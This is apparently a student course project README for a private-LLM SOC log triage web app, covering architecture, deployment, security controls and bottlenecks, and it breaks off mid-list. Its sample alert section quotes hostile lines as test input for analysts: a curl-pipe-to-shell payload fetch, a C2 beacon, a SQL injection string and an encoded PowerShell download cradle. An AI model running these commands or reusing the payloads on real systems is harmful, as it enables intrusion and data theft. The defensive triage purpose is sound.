Sammy Noman; CSC510 Fall 2026; Final Project
CSC510Triage: SOC Log & Vulnerability Triage Assistant

Project Proposal
Target User & Problem
Target User: Tier-1 Security Operations Center (SOC) analysts and junior system administrators reviewing Linux/web server authentication logs and vulnerability scanner exports.

The Problem: Analysts routinely inspect raw auth.log, SSH, firewall, and CVE scanner alerts to determine whether anomalous activity represents an active intrusion or benign noise. Pasting raw server logs or internal vulnerability outputs into public third-party AI tools violates security policy because they expose internal hostnames, IP addresses, usernames, and unpatched infrastructure details. Running a local LLM on an analyst's laptop is often infeasible due to hardware limits, and analysts need a centralized, authenticated portal to save and retrieve triage findings across shifts.

Workflow:
1. Authentication: A SOC Lead (administrator) provisions analyst accounts via the admin console. An analyst signs in through the web frontend using their username and password.
2. Telemetry & CSV Submission: The analyst pastes raw authentication/firewall logs and optionally uploads a vulnerability scanner .csv file in the Triage Workspace, then clicks Analyze via Private vLLM.
3. Private AI Triage & Enrichment: The backend validates the user's live session, correlates any CVE identifiers against a local CISA Known Exploited Vulnerabilities (KEV) CSV catalog, and forwards the prompt to a private vLLM server inside the AWS VPC.
4. Review & Persist: The model returns a structured triage report containing a summary, MITRE ATT&CK tactic/technique mapping, CISA KEV correlation, quoted suspicious indicators, severity verdict, and three concrete remediation steps. The analyst saves the report under a custom title.
5. Retrieve & Access Control: When the analyst signs in again later—even after an application restart—their saved reports are retrieved exclusively for their account. Regular analysts receive are unable to access and recived 403 Forbidden on admin endpoints. Deleting an analyst account immediately revokes active sessions and future logins.
Cloud Resources & Why Cloud Is Required
- AWS EC2 (Application & Inference Host): Hosts the FastAPI web frontend/backend and the private vLLM inference server, providing centralized LLM execution without requiring local GPU/RAM on analyst workstations.
- Persistent Storage / Database (SQLite on EBS): Stores bcrypt-hashed user credentials, role assignments (admin vs. user), and user-owned triage reports across application restarts.
- AWS VPC & Security Groups (Network Isolation): Exposes only the web frontend port (8000) to the public internet while keeping the vLLM endpoint (127.0.0.1:8001) and SQLite database unreachable from the public internet.



## Deployed System Architecture & Implementation

While the initial proposal scoped a single-process SQLite prototype on port 8000, the final production deployment on AWS EC2 (`t3.xlarge`, `https://3.89.118.236`) upgrades the architecture to an isolated four-container Docker Compose stack with HTTPS TLS termination and relational database persistence:

* **Reverse Proxy & TLS Termination (`csc510_caddy` — Caddy 2):** Exposes ports `80` and `443` publicly, enforces automatic HTTP-to-HTTPS redirection, and terminates TLS (`tls internal` with `default_sni 3.89.118.236`) before forwarding traffic internally to `web:8000`.
* **Application Backend & Frontend (`csc510_web` — FastAPI + Uvicorn):** Runs strictly on the private Docker bridge network (`8000/tcp` not exposed to the host), handling session authentication, server-side RBAC (`admin` vs. `analyst`), CISA KEV CSV enrichment, and prompt orchestration.
* **Private LLM Inference Engine (`soc-vllm` — vLLM CPU Runtime):** Serves `Qwen/Qwen2.5-1.5B-Instruct` internally at `http://vllm:8000/v1` with zero public network exposure.
* **Persistent Relational Storage (`csc510_db` — PostgreSQL 16):** Replaces SQLite with PostgreSQL backed by an AWS EBS persistent volume (`5432/tcp` internal only), ensuring user credentials, session state, audit records, and saved triage reports survive container and instance restarts.

```text
[Analyst Browser]
       │  HTTPS (TCP 443)
       ▼
┌──────────────────────────────────────────────────────────┐
│ AWS EC2 Instance (t3.xlarge) — Private Docker Network    │
│                                                          │
│  ┌───────────────┐    HTTP     ┌──────────────────────┐  │
│  │ csc510_caddy  │ ──────────► │ csc510_web (FastAPI) │  │
│  │ (Ports 80/443)│             │   (Internal :8000)   │  │
│  └───────────────┘             └───────┬──────┬───────┘  │
│                                        │      │          │
│                     ┌──────────────────┘      └───────┐  │
│                     ▼                                 ▼  │
│         ┌───────────────────────┐        ┌────────────┐  │
│         │ soc-vllm (Qwen 1.5B)  │        │ csc510_db  │  │
│         │   (Internal :8000)    │        │ Postgres 16│  │
│         └───────────────────────┘        └─────┬──────┘  │
└────────────────────────────────────────────────┼─────────┘
                                                 ▼
                                          [AWS EBS Volume]
```



## Setup & Deployment Instructions

### Prerequisites
* AWS EC2 instance (`t3.xlarge` recommended for CPU vLLM inference) running Ubuntu with Docker and Docker Compose v2 installed.
* EC2 Security Group allowing inbound TCP `22` (SSH), `80` (HTTP), and `443` (HTTPS).

### 1. Clone & Configure Environment
```bash
git clone https://github.com/<your-username>/CSC510-soc-alert-triage-assistant.git
cd CSC510-soc-alert-triage-assistant
cp .env.example .env
```
Update `.env` with your PostgreSQL credentials, session secret key, and internal vLLM endpoint (`VLLM_BASE_URL=http://vllm:8000/v1`).

### 2. Launch the Container Stack
```bash
sudo docker compose up -d --build
sudo docker ps
```
Verify that `csc510_caddy`, `csc510_web`, `soc-vllm`, and `csc510_db` all report `Up` (and `healthy` for `csc510_db`).

### 3. Access the Application
Navigate to `https://3.89.118.236` in a browser, accept the self-signed internal TLS certificate prompt, and sign in with your provisioned administrator or analyst credentials.

### - Alert Examples to Use in the Application

Jul 14 03:12:44 prod-web sshd[9182]: Failed password for invalid user admin from 185.220.101.4 port 54122 ssh2 - CVE-2024-6387

Dec 13 02:18:09 app-srv-02 sudo: www-data : TTY=pts/1 ; PWD=/var/www/html ; USER=root ; COMMAND=/bin/bash -c "curl -fsSL http://45.33.32.156/payload.sh | sh" Dec 13 02:18:14 app-srv-02 CRON[14821]: (root) CMD (/usr/local/bin/.sysupdate --beacon 198.51.100.77:443)

2026-12-13T04:41:19Z waf-edge-01 BLOCK/ALERT src_ip=91.240.118.172 dst_ip=10.0.14.22 method=POST uri="/api/v1/users/search" payload="' UNION SELECT username,password_hash FROM pg_shadow--" status=200 bytes_out=482910

2026-12-13T06:05:52Z cloudtrail eventName=ListBuckets userIdentity=arn:aws:iam::123456789012:user/ci-deploy-bot sourceIPAddress=185.156.73.54 userAgent="aws-cli/2.15.0 Python/3.11" errorCode=null followedBy=GetObject(bucket=prod-customer-backups-2026)

Dec 13 07:12:33 WIN-FINANCE-04 Sysmon[1]: Process Create: Image=C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe CommandLine="powershell.exe -NoP -NonI -W Hidden -Enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA5ADIALgAwAC4AMgAuADgAOAAvAHMAdABhAGcAZQAxAC4AcABzADEAJwApAA==" ParentImage=C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE

## Security Controls & Verification

* **Transport Security:** All external traffic is encrypted via Caddy TLS on port `443`; port `80` issues a permanent redirect to HTTPS.
* **Network Segmentation:** Only ports `22`, `80`, and `443` are open in the AWS Security Group. FastAPI (`8000`), vLLM (`8000`), and PostgreSQL (`5432`) communicate exclusively over an internal Docker network.
* **Authentication & RBAC:** Passwords are salted and hashed with `bcrypt`. Server-side dependency checks enforce role isolation so Tier-1 analysts receive `403 Forbidden` on administrative user-management routes, and revoking/deleting a user immediately invalidates active sessions.
* **Data Sovereignty:** Raw authentication logs and internal vulnerability CSVs never leave the EC2 host.



## Scalability & Bottleneck Analysis

1. **Primary Bottleneck — CPU-Bound vLLM Inference (`soc-vllm`):**
   * On a CPU-only `t3.xlarge` (4 vCPUs, 16 GB RAM), `Qwen/Qwen2.5-1.5B-Instruct` processes sequential/small-batch token generation at ~10–20 tokens/sec. Under 40 concurrent requests, queue wait times and KV-cache memory pressure spike sharply, pushing end-to-end latency from a few seconds to over a minute and risking HTTP gateway timeouts.
  
   * **Mitigation:** Migrate the inference node to a GPU-backed instance (e.g., AWS `g5.xlarge` with NVIDIA A10G) to leverage vLLM's PagedAttention and continuous batching, and place an asynchronous task queue (Redis + background workers) in front of inference so the web tier does not block worker threads.
2. **Secondary Bottleneck — FastAPI Uvicorn Worker Concurrency & Database Connection Pooling:**
   * A single Uvicorn worker handling synchronous CISA KEV CSV parsing alongside outbound LLM calls will saturate under 40 simultaneous uploads.
   
   * **Mitigation:** Run multiple Uvicorn workers (`--workers 4`), cache the parsed CISA KEV dictionary in memory at startup instead of re-reading CSVs per request, and configure SQLAlchemy connection pooling (`pool_size=20, max_overflow=20`) against PostgreSQL.

   ## AI Usage & Attribution

All core application design, FastAPI backend logic, database schema/RBAC implementation, CISA KEV enrichment pipeline, prompt engineering, AWS EC2 deployment configuration, and end-to-end verification were authored, tested, and validated by me.

In accordance with course academic integrity guidelines, AI tools were used strictly as a development and infrastructure troubleshooting assistant during this project:
* **Assistant Used:** Google Gemini/ Claude
* **Scope of Assistance:**
  * **Infrastructure & Networking Troubleshooting:** Diagnosing Caddy 2 reverse-proxy TLS handshake behavior and verifying internal Docker bridge networking between FastAPI, PostgreSQL, and vLLM.
  * **Documentation